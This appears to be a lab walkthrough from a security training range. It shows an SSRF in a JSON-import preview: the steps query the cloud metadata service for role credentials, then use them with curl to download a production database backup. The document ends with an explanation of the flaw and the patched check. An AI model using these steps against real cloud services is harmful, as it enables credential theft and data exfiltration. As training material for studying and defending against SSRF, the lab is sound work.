# CLD-02 · Role credentials from the importer

## Goal

Read the newest database backup in the `nexalink-imports-backups` bucket. The imports service runs on a cloud
instance whose metadata service (`169.254.169.254`) hands out temporary credentials for its role.

## Steps

1. Open http://127.0.0.1:9080 and sign in as `maya.chen` (password `NexaLink!2026`).
2. Go to **Data → Imports**. In **JSON from URL**, preview a partner file first:
   `http://files.partnerdrive.example/files/links.json`. The page shows the records as a table and a JSON tree.
3. Preview the metadata service's role list instead:

   ```
   http://169.254.169.254/latest/meta-data/iam/security-credentials/
   ```

   The answer is one line of text, not JSON, so the page says it can't read it and shows the start of what came
   back: the role name, `nexalink-imports-svc`.
4. Preview the role's credentials:

   ```
   http://169.254.169.254/latest/meta-data/iam/security-credentials/nexalink-imports-svc
   ```

   This one is JSON. The tree shows `AccessKeyId`, `SecretAccessKey`, `Token` and `Expiration`.
5. Use the three values against the range's object storage at http://127.0.0.1:9080/storage/ (AWS Signature
   Version 4, region `eu-west-2`, path-style):

   ```
   export AWS_ACCESS_KEY_ID=… AWS_SECRET_ACCESS_KEY=… AWS_SESSION_TOKEN=…
   curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
     -H "x-amz-security-token: $AWS_SESSION_TOKEN" "http://127.0.0.1:9080/storage/nexalink-imports-backups?list-type=2"
   curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
     -H "x-amz-security-token: $AWS_SESSION_TOKEN" \
     http://127.0.0.1:9080/storage/nexalink-imports-backups/db/2026-12-23/nexalink-prod.sql
   ```

   The listing shows `db/2026-12-23/nexalink-prod.sql` as the newest object. Storage serves it to the credentials
   minted for your import, and the academy marks the lab solved.

## Why it works

The JSON importer fetches the URL with libcurl (`curl_fetch(url)`) and checks nothing. The request comes from the
imports service's instance, so the link-local metadata address answers it and returns the instance role's
credentials, which the import preview then shows you.

## In the patched build

The import goes through `safe_fetch(url, purpose="json")`: only http and https on the usual ports, and the
resolved address must be a partner address. `169.254.169.254` is link-local and refused before any connection.
The page shows only "We couldn't fetch that URL.", and the academy records the attempt as *blocked*.
